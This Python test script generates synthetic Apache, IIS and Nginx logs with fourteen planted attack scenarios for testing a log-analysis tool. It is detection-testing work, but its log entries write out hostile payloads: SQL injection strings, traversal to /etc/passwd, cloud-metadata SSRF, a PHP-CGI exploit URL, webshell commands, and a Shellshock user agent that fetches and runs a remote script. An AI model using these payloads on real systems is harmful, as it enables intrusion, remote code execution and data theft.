#!/usr/bin/env python3
r"""Synthetic web logs with known attacks, for testing IRTEX.

  python3 tests/gen_logs.py OUTDIR [--scale N]       (Linux, macOS)
  py tests\gen_logs.py OUTDIR [--scale N]            (Windows)

--scale multiplies the background traffic: 1 gives about 180,000 requests, 25 about 4.5 million.
Files are UTF-8 with LF line ends on every system.

Writes Apache combined (gzip), IIS W3C and Nginx JSON logs: background browsing on three sites
(one of them answers every unknown path with its single-page-app shell: a soft 404), and these
planted scenarios (all IPs are documentation or test ranges unless the scenario needs an IOC):

  A  92.255.57.10    ARTEX-like agent: app recon markers, tool families in one minute, 120+
                      SQL injection variants refined after errors, a time-based SQLi that
                      delayed the answer, signup, login, IDOR enumeration of /api/users/N,
                      a huge export, a .git dump, a webshell upload and use      (IOC range)
  B  38.244.50.120   listed ARTEX host: a few requests                            (exact IOC)
  C  198.51.100.23   password spray on /wp-login.php, one second apart, then a success
  D  203.0.113.50    bulk download of 300 documents (about 450 MB)
  E  198.51.100.77   nuclei scanner: 404s and catch-all answers only
  F  203.0.113.99    CVE-2024-4577 PHP-CGI exploit answered 200, then a webshell
  G  192.0.2.44      GPTBot reading the site (benign)
  H  203.0.113.140   ARTEX-style intrusion with valid credentials (Google/Microsoft 2026-11):
                      artex-enrich title probes, a one-minute enumeration burst, API calls fixed
                      after 400 answers (api-version), SQL through an API parameter, the MySQL
                      log pointed at a .jsp, numbered short-lived webshells, mass notification mail
     45.135.10.141   same actor from a new IP after containment: reuses webshell s40219.jsp
  I  198.51.100.150  shell commands in the user agent, App Service token store, Kudu console
  J  192.0.2.80      downloads 60 JavaScript chunks and a source map, no images (api-recon)
  K  199.19.77.18    Microsoft IOC with medium confidence (Tor exit): HIGH, not CRITICAL
  L  203.0.113.210   DIVD-style ARTEX case on a helpdesk: package upload, zz proof file, secret
                      searches through the ticket API, loot files named after Intent IDs fetched
                      from the web root, a self-declared tester user agent
     45.135.20.11    same installation from a rotating proxy: reuses Intent ID i13245
  M  198.51.100.210  headless agent calling 40 API routes without a session (401s) and trying
                      7 HTTP methods on one URL within a second
  N  45.135.30.7     forged X-Forwarded-For on every request against the login (rate-limit bypass)
"""
import gzip, json, os, random, sys
from datetime import datetime, timedelta, timezone

R = random.Random(7)
T0 = datetime(2026, 12, 1, 0, 0, 0, tzinfo=timezone.utc)
SITES = {"www.example.com": "apache", "shop.example.com": "json", "portal.example.com": "iis"}
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
]
PAGES = ["/", "/about", "/contact", "/products", "/products/view?id=%d", "/blog/post-%d", "/search?q=shoes", "/cart", "/account", "/api/v1/products?page=%d", "/index.php", "/news.aspx?id=%d"]
STATIC = ["/static/app.js", "/static/site.css", "/img/logo.png", "/favicon.ico", "/static/vendor.js"]
SPA_SIZE = 5123  # shop.example.com answers unknown paths with this page

rows = []  # (ts, site, ip, method, url, status, bytes, ua, ref, user, tt_ms)


XFF = {}  # row index -> X-Forwarded-For (JSON log only)


def add(t, site, ip, m, url, st, b, ua, ref="-", user="-", tt=None, xff=None):
    if xff:
        XFF[(t, ip, url)] = xff
    rows.append((t, site, ip, m, url, st, b, ua, ref, user, tt if tt is not None else R.randint(5, 120)))


def background(n):
    for _ in range(n):
        t = T0 + timedelta(seconds=R.randint(0, 3 * 86400))
        ip = "10.%d.%d.%d" % (R.randint(0, 3), R.randint(0, 255), R.randint(1, 254)) if R.random() < 0.3 else "%d.%d.%d.%d" % (R.choice([81, 82, 85, 86, 90, 91, 109, 176, 188, 212, 213]), R.randint(0, 255), R.randint(0, 255), R.randint(1, 254))
        site = R.choice(list(SITES))
        ua = R.choice(BROWSERS)
        p = R.choice(PAGES)
        if "%d" in p:
            p = p % R.randint(1, 400)
        st, b = 200, R.randint(8000, 60000)
        if R.random() < 0.02:
            st, b = 404, 1245
            p = "/old/%d.html" % R.randint(1, 50)
            if site == "shop.example.com":
                st, b = 200, SPA_SIZE
        if R.random() < 0.03:
            st, b = 304, 0
        add(t, site, ip, "GET", p, st, b, ua, "https://%s/" % site)
        for s in R.sample(STATIC, 2):
            add(t + timedelta(milliseconds=300), site, ip, "GET", s, 200, R.choice([45210, 18233, 3021, 1150, 99001]), ua, "https://%s%s" % (site, p))


def miss(site):
    return (200, SPA_SIZE) if site == "shop.example.com" else (404, 1245)


def scen_a():
    ip, site = "92.255.57.10", "shop.example.com"
    t = T0 + timedelta(days=1, hours=2)
    tools = ["python-requests/2.32.3", "curl/8.7.1", "Go-http-client/1.1", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/131.0.0.0 Safari/537.36"]
    # recon: markers and fan-out in the same minute
    for k, u in enumerate(["/zzz-nonexistent-7731", "/static/app.js.map", "/env.js", "/swagger/v1/swagger.json", "/api-docs", "/forgot-password", "/robots.txt", "/sitemap.xml"] + ["/%s" % w for w in ["admin", "backup", "staging", "dev", "old", "test", ".env", "config.json", "wp-admin", "phpmyadmin", "server-status", ".git/config", "actuator/env", "debug", "console", "api/v1/admin"]]):
        st, b = miss(site)
        if u in ("/static/app.js.map", "/swagger/v1/swagger.json"):
            st, b = 200, 88231
        if u == "/.git/config":
            st, b = 200, 310
        add(t + timedelta(seconds=k // 3), site, ip, "GET", u, st, b, tools[k % 4])
    for k in range(40):
        add(t + timedelta(seconds=10 + k), site, ip, "GET", "/%s/%d" % (R.choice(["dev", "stage", "internal", "v2", "beta", "tmp", "files", "data"]), k), *miss(site), tools[k % 3])
    # SQL injection variants on one parameter, rewritten after errors
    t2 = t + timedelta(minutes=5)
    payloads = ["'", "''", "' OR '1'='1", "1' AND 1=1--", "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--", "1 AND extractvalue(1,concat(0x7e,version()))", "1' ORDER BY %d--", "1'; SELECT pg_sleep(0)--", "1 OR 1=1#", "1' AND SUBSTRING(@@version,1,1)='%d"]
    for k in range(130):
        p = R.choice(payloads)
        if "%d" in p:
            p = p % (k % 9 + 1)
        p += " -- %x" % R.getrandbits(24)  # every payload different, like an agent's
        q = "/api/v1/products?id=" + p.replace(" ", "%20").replace("'", "%27").replace("#", "%23")
        st = R.choice([500, 500, 400, 200, 403])
        add(t2 + timedelta(seconds=3 * k + R.randint(0, 2)), site, ip, "GET", q, st, 220 if st != 200 else 4102, tools[k % 2], tt=R.randint(20, 90))
    add(t2 + timedelta(seconds=400), site, ip, "GET", "/api/v1/products?id=1%27%20AND%20SLEEP(5)--", 200, 4102, tools[0], tt=5210)
    add(t2 + timedelta(seconds=405), site, ip, "GET", "/api/v1/products?id=1%3BWAITFOR%20DELAY%20%270%3A0%3A7%27--", 500, 220, tools[0], tt=7114)
    # XSS, traversal, SSTI, command injection probes
    for k, u in enumerate(["/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/download?file=../../../../etc/passwd", "/search?q={{7*7}}", "/ping?host=127.0.0.1;id", "/api/v1/fetch?url=http://169.254.169.254/latest/meta-data/iam/", "/redirect?next=//evil.oast.fun/x"]):
        add(t2 + timedelta(seconds=420 + k * 4), site, ip, "GET", u, R.choice([400, 500, 200]), 300, tools[1])
    # signup, login, then authenticated IDOR enumeration
    t3 = t + timedelta(minutes=20)
    add(t3, site, ip, "POST", "/register", 201, 512, tools[0])
    add(t3 + timedelta(seconds=2), site, ip, "POST", "/login", 302, 0, tools[0], user="probe7731@mailinator.com")
    for k in range(1, 640):
        add(t3 + timedelta(seconds=5 + k), site, ip, "GET", "/api/users/%d" % k, 200 if k < 600 else 404, R.randint(900, 1400), tools[0], user="probe7731@mailinator.com")
    # usual export is small; this one is huge
    for k in range(8):
        add(T0 + timedelta(hours=k * 5), site, "86.%d.1.5" % k, "GET", "/api/v1/orders/export?limit=50", 200, R.randint(30000, 40000), BROWSERS[0])
    add(t3 + timedelta(minutes=12), site, ip, "GET", "/api/v1/orders/export?limit=1000000", 200, 184_000_000, tools[0], user="probe7731@mailinator.com", tt=48000)
    # .git dump
    for k in range(60):
        add(t3 + timedelta(minutes=15, seconds=k), site, ip, "GET", "/.git/objects/%02x/%038x" % (k, R.getrandbits(152)), 200, R.randint(200, 9000), tools[2])
    # webshell upload and use
    t4 = t3 + timedelta(minutes=30)
    add(t4, site, ip, "POST", "/uploads/avatars/x7.php", 200, 48, tools[0])
    for k, c in enumerate(["id", "whoami", "cat%20/etc/passwd", "ls%20-la%20/var/www", "tar%20czf%20/tmp/d.tgz%20/var/www"]):
        add(t4 + timedelta(seconds=20 + k * 7), site, ip, "GET", "/uploads/avatars/x7.php?cmd=" + c, 200, R.randint(100, 3000), tools[0])


def scen_b():
    t = T0 + timedelta(days=2, hours=4)
    for k, u in enumerate(["/", "/login", "/api/v1/products?page=1", "/.env"]):
        add(t + timedelta(seconds=k * 9), "www.example.com", "38.244.50.120", "GET", u, 200 if k < 3 else 404, 5000, "python-requests/2.31.0")


def scen_c():
    ip = "198.51.100.23"
    t = T0 + timedelta(hours=10)
    for k in range(320):
        add(t + timedelta(seconds=k), "www.example.com", ip, "POST", "/wp-login.php", 200, 4418, BROWSERS[2])
    add(t + timedelta(seconds=321), "www.example.com", ip, "POST", "/wp-login.php", 302, 0, BROWSERS[2])
    add(t + timedelta(seconds=322), "www.example.com", ip, "GET", "/wp-admin/", 200, 52000, BROWSERS[2], user="editor")


def scen_d():
    ip = "203.0.113.50"
    t = T0 + timedelta(days=1, hours=15)
    for k in range(300):
        add(t + timedelta(seconds=k * 2), "portal.example.com", ip, "GET", "/files/contracts/contract-%04d.pdf" % k, 200, R.randint(1_000_000, 2_000_000), "Wget/1.21.4")


def scen_e():
    ip = "198.51.100.77"
    t = T0 + timedelta(hours=20)
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36 Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"
    words = ["wp-config.php.bak", "phpinfo.php", "server-status", ".DS_Store", "admin/config.php", "backup.zip", "db.sql", "cgi-bin/test.cgi", "solr/admin", "jenkins/script", "manager/html", "actuator/heapdump", "owa/auth/x.js", "vpn/../vpns/cfg/smb.conf", "_ignition/execute-solution", "telescope/requests"]
    for k in range(600):
        site = R.choice(["www.example.com", "shop.example.com"])
        u = "/%s/%s" % (R.choice(["a", "b", "c", "d", "e", "f", "app", "x"]), R.choice(words)) if k % 2 else "/" + R.choice(words)
        add(t + timedelta(milliseconds=k * 150), site, ip, "GET", u, *miss(site), ua)


def scen_f():
    ip = "203.0.113.99"
    t = T0 + timedelta(days=2, hours=1)
    add(t, "www.example.com", ip, "POST", "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input", 200, 120, "curl/8.5.0")
    add(t + timedelta(seconds=30), "www.example.com", ip, "POST", "/cgi-bin/zx.php", 200, 30, "curl/8.5.0")
    for k in range(6):
        add(t + timedelta(seconds=60 + k * 10), "www.example.com", ip, "POST", "/cgi-bin/zx.php", 200, R.randint(50, 900), "curl/8.5.0")


def scen_g():
    ip = "192.0.2.44"
    t = T0 + timedelta(days=1)
    for k in range(200):
        add(t + timedelta(seconds=k * 20), "www.example.com", ip, "GET", "/blog/post-%d" % k, 200, R.randint(9000, 40000), "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.2; +https://openai.com/gptbot")


def scen_h():
    ip, site = "203.0.113.140", "www.example.com"
    t = T0 + timedelta(days=2, hours=9)
    ua = "python-requests/2.32.3"
    spoof = BROWSERS[0]
    for k, st in enumerate(SITES):
        add(t + timedelta(seconds=k), st, ip, "GET", "/", 200, 9000, "artex-enrich/1.0")
    # one minute: 150 paths, most of them missing
    t1 = t + timedelta(minutes=3)
    for k in range(150):
        add(t1 + timedelta(milliseconds=k * 380), site, ip, "GET", "/%s" % R.choice(["portal", "hr", "oa", "ecology", "weaver", "mobile", "api", "spa"]) + "/%d.do" % k, *(miss(site) if k % 7 else (200, 3100)), spoof)
    # the agent fixes its own failed API calls
    t2 = t + timedelta(minutes=10)
    for k, path in enumerate(["/api/v1/reports", "/api/v1/firewallRules", "/api/v1/vaults/secrets", "/api/v1/insights/query"]):
        add(t2 + timedelta(seconds=k * 90), site, ip, "GET", path + "?api-version=2016-10-01", 400, 210, ua)
        add(t2 + timedelta(seconds=k * 90 + 28), site, ip, "GET", path + "?api-version=2023-07-01", 200, 18000 + k, ua)
    # SQL through the application's own API, then the MySQL log pointed at the web root
    t3 = t + timedelta(minutes=20)
    add(t3, site, ip, "GET", "/api/ec/dev/table/query?sql=select%20loginid,password%20from%20hrmresource", 200, 64000, ua)
    add(t3 + timedelta(seconds=9), site, ip, "GET", "/api/ec/dev/table/query?sql=set%20global%20general_log_file%3D%27/var/www/html/uploads/s40217.jsp%27", 200, 120, ua)
    # one short-lived shell per command, incrementing names, deleted afterwards
    for k, c in enumerate(["id", "hostname", "cat%20/etc/hosts", "ls%20/home"]):
        n = "/uploads/s%d.jsp" % (40217 + k)
        add(t3 + timedelta(seconds=30 + k * 15), site, ip, "POST", n + "?c=" + c, 200, R.randint(40, 900), ua)
        add(t3 + timedelta(seconds=36 + k * 15), site, ip, "GET", n, 404, 1245, ua)
    # notification function used as a mailer
    t4 = t + timedelta(minutes=40)
    for k in range(30):
        add(t4 + timedelta(seconds=k * 12), site, ip, "POST", "/api/notifications/send", 200, 96, ua)
    # back from a new address after containment, same shell
    t5 = t + timedelta(hours=6)
    add(t5, site, "45.135.10.141", "POST", "/uploads/s40219.jsp?c=whoami", 200, 30, "curl/8.7.1")
    add(t5 + timedelta(seconds=5), site, "45.135.10.141", "POST", "/uploads/s40219.jsp?c=id", 200, 31, "curl/8.7.1")


def scen_i():
    ip, site = "198.51.100.150", "portal.example.com"
    t = T0 + timedelta(days=1, hours=7)
    add(t, site, ip, "GET", "/", 400, 300, "() { :; }; /bin/bash -c 'curl -s http://203.0.113.9/a.sh|sh'")
    add(t + timedelta(seconds=4), site, ip, "GET", "/index.aspx", 200, 9000, "Mozilla/5.0 $(wget -qO- http://203.0.113.9/x)")
    add(t + timedelta(seconds=9), site, ip, "GET", "/.auth/me", 200, 2400, "python-requests/2.32.3")
    add(t + timedelta(seconds=12), site, ip, "GET", "/api/fetch?url=http://169.254.169.254/metadata/identity/oauth2/token%3Fresource%3Dhttps://vault.azure.net", 200, 1800, "python-requests/2.32.3")
    add(t + timedelta(seconds=20), site, ip, "GET", "/api/vfs/site/wwwroot/web.config", 200, 4200, "python-requests/2.32.3")
    add(t + timedelta(seconds=25), site, ip, "POST", "/api/command", 200, 300, "python-requests/2.32.3")


def scen_j():
    ip, site = "192.0.2.80", "shop.example.com"
    t = T0 + timedelta(days=1, hours=18)
    add(t, site, ip, "GET", "/", 200, 3100, BROWSERS[2])
    for k in range(60):
        add(t + timedelta(seconds=1 + k // 4), site, ip, "GET", "/static/js/%d.%08x.chunk.js" % (k, R.getrandbits(32)), 200, R.randint(2000, 90000), BROWSERS[2])
    add(t + timedelta(seconds=20), site, ip, "GET", "/static/js/main.4f1c2a9b.js.map", 200, 912000, BROWSERS[2])


def scen_k():
    t = T0 + timedelta(days=2, hours=12)
    for k, u in enumerate(["/", "/login", "/api/v1/products?page=2"]):
        add(t + timedelta(seconds=k * 30), "www.example.com", "199.19.77.18", "GET", u, 200, 7000, BROWSERS[1])


def scen_l():
    ip, site = "203.0.113.210", "shop.example.com"
    t = T0 + timedelta(days=2, hours=19)
    ua = "python-requests/2.32.3"
    add(t, site, ip, "GET", "/api/v1/tickets?expand=true", 200, 2300, ua, user="artex.ops@example.com")
    add(t + timedelta(seconds=40), site, ip, "POST", "/api/v1/packages", 201, 512, ua, user="artex.ops@example.com")
    add(t + timedelta(seconds=55), site, ip, "GET", "/zzproof12517_13b45db9.txt", 200, 24, ua)
    for k, q in enumerate(["id_rsa", "BEGIN+OPENSSH", "secret_key_base", "api_key", "DEPLOY_KEY", "personal+access+token", "wachtwoord", "password", "database.yml"]):
        add(t + timedelta(minutes=2, seconds=k * 6), site, ip, "GET", "/api/v1/tickets/search?query=" + q, 200, R.randint(800, 9000), ua, user="artex.ops@example.com")
    for k, (f, b) in enumerate([("/i93_d042982338b5.out", 41200), ("/i13129_users.jsonl", 9_400_000), ("/i13129_tokens.jsonl", 88000), ("/z35out.txt", 5200), ("/i13840_site.zip", 52_000_000)]):
        add(t + timedelta(minutes=10, seconds=k * 30), site, ip, "GET", f, 200, b, "curl/8.7.1")
    add(t + timedelta(minutes=12), site, ip, "GET", "/", 200, 3100, "pentest-probe-i5938/1.0")
    for k in range(3):
        add(t + timedelta(minutes=14, seconds=k), site, ip, "GET", "/zz-i13245-c-%d?tok=I13245C%d" % (k + 1, k + 1), 404 if site != "shop.example.com" else 200, SPA_SIZE, "curl/8.7.1")
    t2 = t + timedelta(hours=3)
    for k in range(3):
        add(t2 + timedelta(seconds=k * 4), site, "45.135.20.11", "GET", "/zz-i13245-j-%d?tok=I13245J%d" % (k + 1, k + 1), 200, SPA_SIZE, "curl/8.7.1")
    add(t2 + timedelta(seconds=20), site, "45.135.20.11", "GET", "/i13245win_1790069380.out", 200, 310000, "curl/8.7.1")


def scen_m():
    ip, site = "198.51.100.210", "portal.example.com"
    t = T0 + timedelta(days=1, hours=21)
    ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/131.0.0.0 Safari/537.36"
    add(t, site, ip, "GET", "/", 200, 9000, ua)
    for k, r in enumerate(["users", "orders", "invoices", "admin/settings", "reports", "audit", "roles", "keys", "tokens", "billing"] * 4):
        add(t + timedelta(seconds=2 + k * 3), site, ip, "GET", "/api/v2/%s/%d" % (r, k), 401, 120, ua)
    for k, m in enumerate(["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"]):
        add(t + timedelta(minutes=3, milliseconds=k * 140), site, ip, m, "/api/v2/admin/export", 405 if m != "OPTIONS" else 200, 0, ua)


def scen_n():
    ip, site = "45.135.30.7", "shop.example.com"
    t = T0 + timedelta(days=1, hours=3)
    for k in range(60):
        xff = "%d.%d.%d.%d" % (R.randint(11, 220), R.randint(0, 255), R.randint(0, 255), R.randint(1, 254))
        add(t + timedelta(seconds=k * 2), site, ip, "POST", "/api/auth/login", 401 if k < 59 else 200, 90, BROWSERS[0], xff=xff)


def clf(t):
    return t.strftime("%d/%b/%Y:%H:%M:%S +0000")


def main():
    if len(sys.argv) < 2 or sys.argv[1].startswith("-"):
        sys.exit("usage: gen_logs.py OUTDIR [--scale N]")
    out = sys.argv[1]
    scale = int(sys.argv[sys.argv.index("--scale") + 1]) if "--scale" in sys.argv else 1
    os.makedirs(out, exist_ok=True)
    background(60000 * scale)
    for s in (scen_a, scen_b, scen_c, scen_d, scen_e, scen_f, scen_g, scen_h, scen_i, scen_j, scen_k, scen_l, scen_m, scen_n):
        s()
    rows.sort(key=lambda r: r[0])
    ap = gzip.open(os.path.join(out, "www_access.log.gz"), "wt", encoding="utf-8", newline="\n")
    js = open(os.path.join(out, "shop_access.json.log"), "w", encoding="utf-8", newline="\n")
    iis = open(os.path.join(out, "u_ex261201.log"), "w", encoding="utf-8", newline="\n")
    iis.write("#Software: Microsoft Internet Information Services 10.0\n#Version: 1.0\n#Date: 2026-12-01 00:00:00\n")
    iis.write("#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status sc-bytes time-taken\n")
    for t, site, ip, m, url, st, b, ua, ref, user, tt in rows:
        if SITES[site] == "apache":
            ap.write('%s - %s [%s] "%s %s HTTP/1.1" %d %s "%s" "%s"\n' % (ip, user, clf(t), m, url, st, b if b else "-", ref, ua))
        elif SITES[site] == "json":
            js.write(json.dumps({"time_iso8601": t.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "remote_addr": ip, "remote_user": user if user != "-" else "", "request_method": m, "request_uri": url, "status": st, "body_bytes_sent": b, "http_user_agent": ua, "http_referer": ref if ref != "-" else "", "host": site, "request_time": "%.3f" % (tt / 1000.0), "http_x_forwarded_for": XFF.get((t, ip, url), "")}) + "\n")
        else:
            stem, _, q = url.partition("?")
            iis.write("%s %s 10.0.0.5 %s %s %s 443 %s %s %s %s %d 0 0 %d %d\n" % (t.strftime("%Y-%m-%d"), t.strftime("%H:%M:%S"), m, stem, q or "-", user.replace(" ", "+"), ip, ua.replace(" ", "+"), ref, st, b, tt))
    ap.close(); js.close(); iis.close()
    print("%d requests written to %s" % (len(rows), out))


if __name__ == "__main__":
    main()
